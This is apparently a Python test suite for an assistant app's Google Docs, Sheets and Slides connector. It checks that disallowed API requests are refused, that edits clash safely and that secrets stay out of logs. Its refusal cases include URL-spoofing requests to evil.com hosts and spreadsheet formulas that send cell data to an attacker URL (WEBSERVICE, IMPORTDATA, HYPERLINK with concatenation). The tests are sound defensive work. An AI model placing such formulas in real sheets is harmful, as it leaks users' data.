        ("POST", "https://docs.googleapis.com/v1/documents/%s:batchUpdate" % doc_id, None, {"requests": []}),
        ("POST", "https://sheets.googleapis.com/v4/spreadsheets", None, {"properties": {"title": "GuardSheet"}}),
        ("GET", "https://sheets.googleapis.com/v4/spreadsheets/%s" % sheet_id, None, None),
        ("GET", "https://sheets.googleapis.com/v4/spreadsheets/%s" % sheet_id, {"includeGridData": "false"}, None),
        ("POST", "https://sheets.googleapis.com/v4/spreadsheets/%s:batchUpdate" % sheet_id, None, {"requests": []}),
        ("GET", "https://sheets.googleapis.com/v4/spreadsheets/%s/values/Budget!A1:B2" % sheet_id, {"valueRenderOption": "FORMULA"}, None),
        ("PUT", "https://sheets.googleapis.com/v4/spreadsheets/%s/values/Budget!A1:A1" % sheet_id, {"valueInputOption": "USER_ENTERED"}, {"values": [["Item"]]}),
        ("POST", "https://sheets.googleapis.com/v4/spreadsheets/%s/values/Budget!A1:append" % sheet_id, {"valueInputOption": "USER_ENTERED", "insertDataOption": "INSERT_ROWS"}, {"values": [["Extra", 1]]}),
        ("POST", "https://slides.googleapis.com/v1/presentations", None, {"title": "GuardSlides"}),
        ("GET", "https://slides.googleapis.com/v1/presentations/%s" % slides_id, None, None),
        ("POST", "https://slides.googleapis.com/v1/presentations/%s:batchUpdate" % slides_id, None, {"requests": []}),
        ("GET", "https://www.googleapis.com/drive/v3/files/%s" % doc_id, {"fields": google.FILES_DRIVE_FIELDS}, None),
    ]
    for meth, url, params, body in allowed_cases:
        st_a, rep_a = google.connector_api_request("files", meth, url, params=params, body=body, scopes=[SCOPE_DRIVE_FILE])
        ok(st_a == 200, "guard allows %s %s (got %s %s)" % (meth, url, st_a, rep_a))

    # Every near-miss and disallowed request must be refused BEFORE any HTTP call!
    refused_cases = [
        # Encoded slashes, //, .., @host, port, fragment, other hosts
        ("GET", "https://docs.googleapis.com/v1/documents/%s%%2F..%%2F%s" % (doc_id, doc_id), None, "encoded slash"),
        ("GET", "https://docs.googleapis.com/v1/documents/%s%%2fother" % doc_id, None, "encoded slash lower"),
        ("GET", "https://docs.googleapis.com//v1/documents/%s" % doc_id, None, "double slash //"),
        ("GET", "https://docs.googleapis.com/v1/../v1/documents/%s" % doc_id, None, "dot-dot traversal"),
        ("GET", "https://docs.googleapis.com@evil.com/v1/documents/%s" % doc_id, None, "@host spoof"),
        ("GET", "https://docs.googleapis.com:443/v1/documents/%s" % doc_id, None, "explicit port"),
        ("GET", "https://docs.googleapis.com/v1/documents/%s#frag" % doc_id, None, "fragment"),
        ("GET", "http://docs.googleapis.com/v1/documents/%s" % doc_id, None, "http scheme"),
        ("GET", "https://evil.example/v1/documents/%s" % doc_id, None, "other host"),
        ("GET", "https://docs.googleapis.com.evil.com/v1/documents/%s" % doc_id, None, "subdomain spoof"),
        ("GET", "https://sheets.googleapis.com/v4/spreadsheets/%s/values/Budget%%2F..%%2Fother" % sheet_id, None, "encoded slash in range"),
        ("GET", "https://sheets.googleapis.com/v4/spreadsheets/%s/values/Budget!A1:clear" % sheet_id, None, "clear on GET values"),
        ("POST", "https://sheets.googleapis.com/v4/spreadsheets/%s/values/Budget!A1:clear" % sheet_id, None, "clear on POST values"),
        # Wrong methods
        ("GET", "https://docs.googleapis.com/v1/documents", None, "GET docs list"),
        ("DELETE", "https://docs.googleapis.com/v1/documents/%s" % doc_id, None, "DELETE doc"),
        ("PATCH", "https://docs.googleapis.com/v1/documents/%s" % doc_id, None, "PATCH doc"),
        ("GET", "https://sheets.googleapis.com/v4/spreadsheets", None, "GET sheets list"),
        ("DELETE", "https://sheets.googleapis.com/v4/spreadsheets/%s" % sheet_id, None, "DELETE sheet"),
        ("GET", "https://slides.googleapis.com/v1/presentations", None, "GET slides list"),
        ("DELETE", "https://slides.googleapis.com/v1/presentations/%s" % slides_id, None, "DELETE slides"),
        ("DELETE", "https://www.googleapis.com/drive/v3/files/%s" % doc_id, {"fields": google.FILES_DRIVE_FIELDS}, "DELETE Drive file"),
        ("PATCH", "https://www.googleapis.com/drive/v3/files/%s" % doc_id, {"fields": google.FILES_DRIVE_FIELDS}, "PATCH Drive file"),
        # Drive metadata extra/missing/wrong fields & params
        ("GET", "https://www.googleapis.com/drive/v3/files/%s" % doc_id, None, "Drive GET missing fields"),
        ("GET", "https://www.googleapis.com/drive/v3/files/%s" % doc_id, {"fields": "id,name"}, "Drive GET partial fields"),
        ("GET", "https://www.googleapis.com/drive/v3/files/%s" % doc_id, {"fields": google.FILES_DRIVE_FIELDS + ",permissions"}, "Drive GET extra field permissions"),
        ("GET", "https://www.googleapis.com/drive/v3/files/%s" % doc_id, {"fields": google.FILES_DRIVE_FIELDS, "alt": "media"}, "Drive GET extra param alt=media"),
        ("GET", "https://www.googleapis.com/drive/v3/files/%s?extra=1" % doc_id, {"fields": google.FILES_DRIVE_FIELDS}, "Drive GET smuggled query param"),
        # Drive list / upload / delete / share / permissions / copy / export / batch
        ("GET", "https://www.googleapis.com/drive/v3/files", None, "Drive list"),
        ("GET", "https://www.googleapis.com/drive/v3/files", {"fields": google.FILES_DRIVE_FIELDS}, "Drive list with fields"),
        ("POST", "https://www.googleapis.com/drive/v3/files", None, "Drive create"),
        ("POST", "https://www.googleapis.com/upload/drive/v3/files", None, "Drive upload"),
        ("GET", "https://www.googleapis.com/drive/v3/files/%s/permissions" % doc_id, None, "Drive permissions GET"),
        ("POST", "https://www.googleapis.com/drive/v3/files/%s/permissions" % doc_id, None, "Drive share POST"),
        ("POST", "https://www.googleapis.com/drive/v3/files/%s/copy" % doc_id, None, "Drive copy"),
        ("GET", "https://www.googleapis.com/drive/v3/files/%s/export" % doc_id, {"mimeType": "application/pdf"}, "Drive export"),
        ("POST", "https://www.googleapis.com/batch/drive/v3", None, "Drive batch"),
        # Unowned IDs: backup file, History Ledger, chat ID, cross-kind ID
        ("GET", "https://www.googleapis.com/drive/v3/files/%s" % BACKUP_FILE_ID, {"fields": google.FILES_DRIVE_FIELDS}, "backup file id on Drive"),
        ("GET", "https://docs.googleapis.com/v1/documents/%s" % BACKUP_FILE_ID, None, "backup file id on Docs"),
        ("GET", "https://www.googleapis.com/drive/v3/files/%s" % LEDGER_FILE_ID, {"fields": google.FILES_DRIVE_FIELDS}, "History Ledger id on Drive"),
        ("GET", "https://sheets.googleapis.com/v4/spreadsheets/%s" % LEDGER_FILE_ID, None, "History Ledger id on Sheets"),
        ("GET", "https://docs.googleapis.com/v1/documents/%s" % CHAT_PASTED_ID, None, "id from chat"),
        ("POST", "https://docs.googleapis.com/v1/documents/%s:batchUpdate" % CHAT_PASTED_ID, None, "batchUpdate on chat id"),
        ("GET", "https://docs.googleapis.com/v1/documents/%s" % sheet_id, None, "cross-kind sheet id on Docs host"),
        ("GET", "https://sheets.googleapis.com/v4/spreadsheets/%s" % doc_id, None, "cross-kind doc id on Sheets host"),
        ("GET", "https://slides.googleapis.com/v1/presentations/%s" % doc_id, None, "cross-kind doc id on Slides host"),
    ]
    for meth, url, params, label in refused_cases:
        n_before = len(FAKE.calls)
        st_r, rep_r = google.connector_api_request("files", meth, url, params=params, scopes=[SCOPE_DRIVE_FILE])
        ok(st_r == 0 and isinstance(rep_r, dict) and rep_r.get("ok") is False and len(FAKE.calls) == n_before,
           "guard refuses %s before network (%s)" % (label, rep_r.get("code") if isinstance(rep_r, dict) else rep_r))

    # Wider Drive scopes refused even for 'files'
    for bad_scope in (
        "https://www.googleapis.com/auth/drive",
        "https://www.googleapis.com/auth/drive.readonly",
        "https://www.googleapis.com/auth/drive.metadata.readonly",
        SCOPE_GMAIL,
    ):
        n_before = len(FAKE.calls)
        st_s, rep_s = google.connector_api_request("files", "POST", "https://docs.googleapis.com/v1/documents", scopes=[bad_scope])
        ok(st_s == 0 and rep_s.get("code") == "undeclared_scope" and len(FAKE.calls) == n_before,
           "files refuses wider/other scope %s" % bad_scope)

    # Non-installed 'files' look-alike refused
    orig_inst = connectors.is_installed_connector
    connectors.is_installed_connector = lambda n: False
    try:
        n_before = len(FAKE.calls)
        st_li, rep_li = google.connector_api_request("files", "POST", "https://docs.googleapis.com/v1/documents", scopes=[SCOPE_DRIVE_FILE])
        ok(st_li == 0 and rep_li.get("code") == "bad_connector" and len(FAKE.calls) == n_before,
           "look-alike non-installed 'files' connector refused before network")
    finally:
        connectors.is_installed_connector = orig_inst
finally:
    connectors._CURRENT_KIND.reset(cv_k)
    connectors._CURRENT_CONNECTOR.reset(cv_f)

# =============================================================================
print("4. Gmail and Calendar unchanged (work on own paths, refused on Drive / drive.file / Docs)")
# =============================================================================
cv_g = connectors._CURRENT_CONNECTOR.set("gmail")
try:
    st_gm, _ = google.connector_api_request("gmail", "GET", "https://www.googleapis.com/gmail/v1/users/me/messages", scopes=[SCOPE_GMAIL])
    ok(st_gm == 200, "gmail GET messages still allowed")
    n_b = len(FAKE.calls)
    st_gp, rep_gp = google.connector_api_request("gmail", "POST", "https://www.googleapis.com/gmail/v1/users/me/messages/send", scopes=[SCOPE_GMAIL])
    ok(st_gp == 0 and rep_gp.get("code") == "bad_method" and len(FAKE.calls) == n_b, "gmail POST refused")
    st_gd, rep_gd = google.connector_api_request("gmail", "GET", "https://www.googleapis.com/drive/v3/files/%s" % doc_id, params={"fields": google.FILES_DRIVE_FIELDS}, scopes=[SCOPE_DRIVE_FILE])
    ok(st_gd == 0 and len(FAKE.calls) == n_b, "gmail Drive access refused")
    st_gdoc, _ = google.connector_api_request("gmail", "POST", "https://docs.googleapis.com/v1/documents", scopes=[SCOPE_DRIVE_FILE])
    ok(st_gdoc == 0 and len(FAKE.calls) == n_b, "gmail Docs access refused")
finally:
    connectors._CURRENT_CONNECTOR.reset(cv_g)

cv_c = connectors._CURRENT_CONNECTOR.set("calendar")
try:
    st_c1, _ = google.connector_api_request("calendar", "GET", "https://www.googleapis.com/calendar/v3/calendars/primary/events", scopes=[SCOPE_CAL_R])
    st_c2, _ = google.connector_api_request("calendar", "GET", "https://www.googleapis.com/calendar/v3/calendars/en.usa%23holiday%40group.v.calendar.google.com/events", scopes=[SCOPE_CAL_R])
    st_c3, _ = google.connector_api_request("calendar", "POST", "https://www.googleapis.com/calendar/v3/calendars/primary/events", body={"summary": "Hi"}, scopes=[SCOPE_CAL_W])
    ok(st_c1 == 200 and st_c2 == 200 and st_c3 == 200, "calendar GET (including %23 holidays) and POST still allowed")
    n_b = len(FAKE.calls)
    st_cd, _ = google.connector_api_request("calendar", "GET", "https://www.googleapis.com/drive/v3/files/%s" % doc_id, params={"fields": google.FILES_DRIVE_FIELDS}, scopes=[SCOPE_DRIVE_FILE])
    st_cdoc, _ = google.connector_api_request("calendar", "POST", "https://docs.googleapis.com/v1/documents", scopes=[SCOPE_DRIVE_FILE])
    ok(st_cd == 0 and st_cdoc == 0 and len(FAKE.calls) == n_b, "calendar Drive and Docs access refused")
finally:
    connectors._CURRENT_CONNECTOR.reset(cv_c)

# Reading/editing a backup or chat ID via tool is refused before any network call
n_b = len(FAKE.calls)
ok(reg.call_tool_guarded("files_read", {"file": BACKUP_FILE_ID})["code"] == "not_found" and len(FAKE.calls) == n_b,
   "files_read refuses backup file id before any network call")
ok(reg.call_tool_guarded("files_read", {"file": CHAT_PASTED_ID})["code"] == "not_found" and len(FAKE.calls) == n_b,
   "files_read refuses chat-pasted id before any network call")

# =============================================================================
print("5. Clash handling (Docs, Slides, Sheets)")
# =============================================================================
# Doc clash: revision changes between GET and batchUpdate
FAKE.force_clash_once.add(doc_id)
_c_dc, st_dc, rep_dc = confirm_tool("files_edit", {"file": doc_id, "change": {"op": "append", "text": "Should clash"}})
ok(st_dc == 200 and rep_dc["state"] == "failed" and "clash" in rep_dc["result_summary"].lower(),
   "Doc revision clash fails cleanly without overwriting: %s" % rep_dc)
# Direct check of clash payload (returns latest content after re-read)
FAKE.force_clash_once.add(doc_id)
cv_f = connectors._CURRENT_CONNECTOR.set("files")
cv_k = connectors._CURRENT_KIND.set("acts")
try:
    mod_files = sys.modules["rivia_connector_files"]
    cl_doc = mod_files.file_edit(doc_id, {"op": "append", "text": "Should clash again"})
    ok(cl_doc["ok"] is False and cl_doc["code"] == "clash" and "Jordan edited this meanwhile" in (cl_doc.get("latest") or {}).get("text", ""),
       "Doc clash re-reads and returns latest content: %s" % cl_doc.get("msg"))

    # Slides clash
    FAKE.force_clash_once.add(slides_id)
    cl_sl = mod_files.file_edit(slides_id, {"op": "update_slide", "slide": 1, "title": "Overwrite?"})
    ok(cl_sl["ok"] is False and cl_sl["code"] == "clash"
       and (cl_sl.get("latest") or {}).get("slides", [{}])[0].get("title") == "Jordan edited slide 1",
       "Slides clash re-reads and returns latest slides: %s" % cl_sl.get("msg"))

    # Sheet clash: Jordan edits Budget!A3:B3 directly on Google after Rivia's last read
    FAKE.sheets[sheet_id]["values"]["Budget"][2] = ["Jordan changed this", 99]
    n_puts_before = sum(1 for m, u, _ in FAKE.calls if m == "PUT" and sheet_id in u)
    cl_sh = mod_files.file_edit(sheet_id, {"op": "update_range", "range": "Budget!A3:B3", "rows": [["Rivia overwrite", 1]]})
    n_puts_after = sum(1 for m, u, _ in FAKE.calls if m == "PUT" and sheet_id in u)
    ok(cl_sh["ok"] is False and cl_sh["code"] == "clash" and n_puts_after == n_puts_before
       and cl_sh["latest"]["rows"] == [["Jordan changed this", 99]],
       "Sheet clash compares current values first, sends zero PUTs, and returns latest values")

    # No delete, share, or move op in file_edit
    for bad_op in ("delete", "share", "move"):
        r_no = mod_files.file_edit(doc_id, {"op": bad_op})
        ok(r_no["ok"] is False and r_no["code"] == "not_supported" and "https://docs.google.com/document/d/" in r_no.get("link", ""),
           "file_edit refuses op=%s and gives Jordan the link" % bad_op)

    # =========================================================================
    print("6. Formula refusals, raw request refusals, SERVICE_DISABLED, limits, not connected")
    # =========================================================================
    bad_formulas = [
        '=IMPORTHTML("https://evil.example", "table", 1)',
        '=IMPORTXML("https://evil.example", "//a")',
        '=IMPORTRANGE("other_sheet", "A1:B2")',
        '=IMPORTDATA("https://evil.example/a.csv")',
        '=IMPORTFEED("https://evil.example/rss")',
        '=image("https://evil.example/pixel.png")',
        '=WEBSERVICE("https://evil.example/exfil")',
        '=IF(A1>0, IMPORTDATA("https://evil.example/x"), "ok")',
        '=HYPERLINK("http://insecure.example", "Click")',
        '=HYPERLINK("javascript:alert(1)", "Click")',
        '=HYPERLINK("ftp://files.example/a", "Click")',
        '=HYPERLINK(A1, "Dynamic")',
        '=HYPERLINK("https://evil.example/"&A1, "Exfil")',
    ]
    for bf in bad_formulas:
        r_fc = mod_files.file_create("sheet", "Bad Formula", {"rows": [[bf]]})
        r_fe = mod_files.file_edit(sheet_id, {"op": "append_rows", "rows": [[bf]]})
        ok(r_fc["ok"] is False and r_fc["code"] == "bad_input" and r_fe["ok"] is False and r_fe["code"] == "bad_input",
           "refuses dangerous formula %s on create & edit" % bf)

    # Raw Google API requests refused
    ok(mod_files.file_create("doc", "Raw", {"requests": [{"insertText": {}}]})["code"] == "bad_input",
       "refuses raw Google requests on create")
    ok(mod_files.file_edit(doc_id, {"requests": [{"insertText": {}}]})["code"] == "bad_input",
       "refuses raw Google requests on edit")

    # SERVICE_DISABLED gives one plain sentence naming the API
    for host, expected_api, call_fn in (
        ("docs.googleapis.com", "Google Docs API", lambda: mod_files.file_create("doc", "Test", "hi")),
        ("sheets.googleapis.com", "Google Sheets API", lambda: mod_files.file_create("sheet", "Test", [["a"]])),
        ("slides.googleapis.com", "Google Slides API", lambda: mod_files.file_create("slides", "Test", [{"title": "T"}])),
        ("www.googleapis.com", "Google Drive API", lambda: mod_files.file_read(doc_id)),
    ):
        FAKE.service_disabled_host = host
        r_sd = call_fn()
        FAKE.service_disabled_host = None
        msg = r_sd.get("msg", "")
        ok(r_sd["ok"] is False and r_sd["code"] == "api_not_enabled" and expected_api in msg and "\n" not in msg,
           "SERVICE_DISABLED on %s gives one plain sentence naming %s: %s" % (host, expected_api, msg))

    # Limits: 100,000 chars, 5,000 cells, 40 slides, 20 creates/day
    ok(mod_files.file_create("doc", "Huge", "x" * 100_001)["code"] == "bad_input", "refuses >100,000 chars")
    ok(mod_files.file_create("sheet", "HugeSheet", [[1] * 100 for _ in range(51)])["code"] == "bad_input", "refuses >5,000 cells")
    ok(mod_files.file_create("slides", "HugeDeck", [{"title": "S%d" % i} for i in range(41)])["code"] == "bad_input", "refuses >40 slides")

    # Daily create cap: set today's count to 20 and verify 21st is refused
    fcon = kit.open_db("files", "files.db")
    fcon.execute("insert or replace into create_counts(day, n) values (?, 20)", (kit.today(),))
    fcon.close()
    n_b = len(FAKE.calls)
    r_lim = mod_files.file_create("doc", "Twenty First", "hi")
    ok(r_lim["ok"] is False and r_lim["code"] == "daily_limit" and len(FAKE.calls) == n_b,
       "refuses 21st create of the day before network: %s" % r_lim)
    # Reset daily count for remaining checks
    fcon = kit.open_db("files", "files.db")
    fcon.execute("insert or replace into create_counts(day, n) values (?, 3)", (kit.today(),))
    fcon.close()

    # Not connected (no token file) and missing drive.file scope
    os.remove(TOKEN_FILE)
    r_nc = mod_files.file_create("doc", "NoAuth", "hi")
    ok(r_nc["ok"] is False and r_nc["code"] == "not_connected", "no Google token returns not_connected: %s" % r_nc)
    save_fake_tokens([SCOPE_CAL_R])  # missing drive.file
    r_ms = mod_files.file_create("doc", "NoDriveFile", "hi")
    ok(r_ms["ok"] is False and r_ms["code"] == "needs_google_permission" and r_ms.get("scopes") == [SCOPE_DRIVE_FILE],
       "missing drive.file returns needs_google_permission: %s" % r_ms)
    save_fake_tokens([SCOPE_CAL_R, SCOPE_DRIVE_FILE, SCOPE_GMAIL, SCOPE_CAL_W])
finally:
    connectors._CURRENT_KIND.reset(cv_k)
    connectors._CURRENT_CONNECTOR.reset(cv_f)

# =============================================================================
print("7. Trust ladder + taint: even at mode 3, edit after outside text always gets a card")
# =============================================================================
body_db = os.path.join(RIVIA_DIR, "body.db")
bcon2 = sqlite3.connect(body_db)
skills.prepare(bcon2)
bcon2.execute("insert or replace into skill_modes values('tool:files_edit', 3, ?, 'app_button', 'raised')", (time.time(),))
bcon2.commit()
bcon2.close()
ok(connectors._tool_mode("files_edit") == 3, "files_edit can be raised to mode 3 on the trust ladder")
taint.clear()
r_mode3_clean = reg.call_tool_guarded("files_edit", {"file": doc_id, "change": {"op": "append", "text": "Auto edit when untainted"}})
ok(r_mode3_clean.get("ok") is True and r_mode3_clean.get("status") != "needs_confirm",
   "at mode 3 with no taint, files_edit runs directly")
# Now read the file -> marks taint -> edit MUST show a Confirm card!
reg.call_tool_guarded("files_read", {"file": doc_id})
ok(taint.is_tainted(), "files_read marks taint")
r_mode3_tainted = reg.call_tool_guarded("files_edit", {"file": doc_id, "change": {"op": "append", "text": "After outside text"}})
ok(r_mode3_tainted.get("ok") is True and r_mode3_tainted.get("status") == "needs_confirm"
   and "(after reading outside text)" in r_mode3_tainted.get("summary", ""),
   "even at mode 3, files_edit after outside text ALWAYS gets a Confirm card: %s" % r_mode3_tainted)

# =============================================================================
print("8. No file content or token in any log (today.db, core.db connector_pending)")
# =============================================================================
sensitive = [FAKE_ACCESS, FAKE_REFRESH, SECRET_DOC_BODY, SECRET_SHEET_CELL, SECRET_SLIDE_BULLET]
for db_name in ("today.db", "core.db"):
    db_p = os.path.join(RIVIA_DIR, db_name)
    if not os.path.exists(db_p):
        continue
    con_l = sqlite3.connect(db_p)
    dump = "\n".join(con_l.iterdump())
    con_l.close()
    for secret in sensitive:
        ok(secret not in dump, "no secret/content %r in %s" % (secret[:20], db_name))

google.CONNECTOR_HTTP = ORIG_HTTP
shutil.rmtree(TMP, ignore_errors=True)
print("\n%d checks, %d failed" % (CHECKS, len(FAILED)))
if FAILED:
    for f in FAILED:
        print("FAILED:", f)
    sys.exit(1)

    # append on non-empty doc prepends a newline before the appended paragraph
    doc_nonempty = {
        "documentId": "doc-nl",
        "title": "Gear",
        "body": {"content": [
            {"startIndex": 1, "endIndex": 9, "paragraph": {"elements": [{"startIndex": 1, "endIndex": 9, "textRun": {"content": "dry bag\n"}}]}},
        ]},
    }
    captured_reqs = []
    def _cap_req(method, url, body=None, **_kw):
        if method == "GET":
            return 200, doc_nonempty
        captured_reqs.append(body)
        return 200, {}
    with patch.object(fc, "_http_json", side_effect=_cap_req):
        fc._edit_doc("doc-nl", "append", [{"type": "paragraph", "text": "spare oarlock"}])
    all_ins = [r["insertText"]["text"] for b in captured_reqs for r in (b or {}).get("requests", []) if "insertText" in r]
    ok(all_ins and all_ins[0] == "\n" and "spare oarlock" in "".join(all_ins),
       f"append on non-empty doc prepends newline: {all_ins}")

print("docs connector OK")
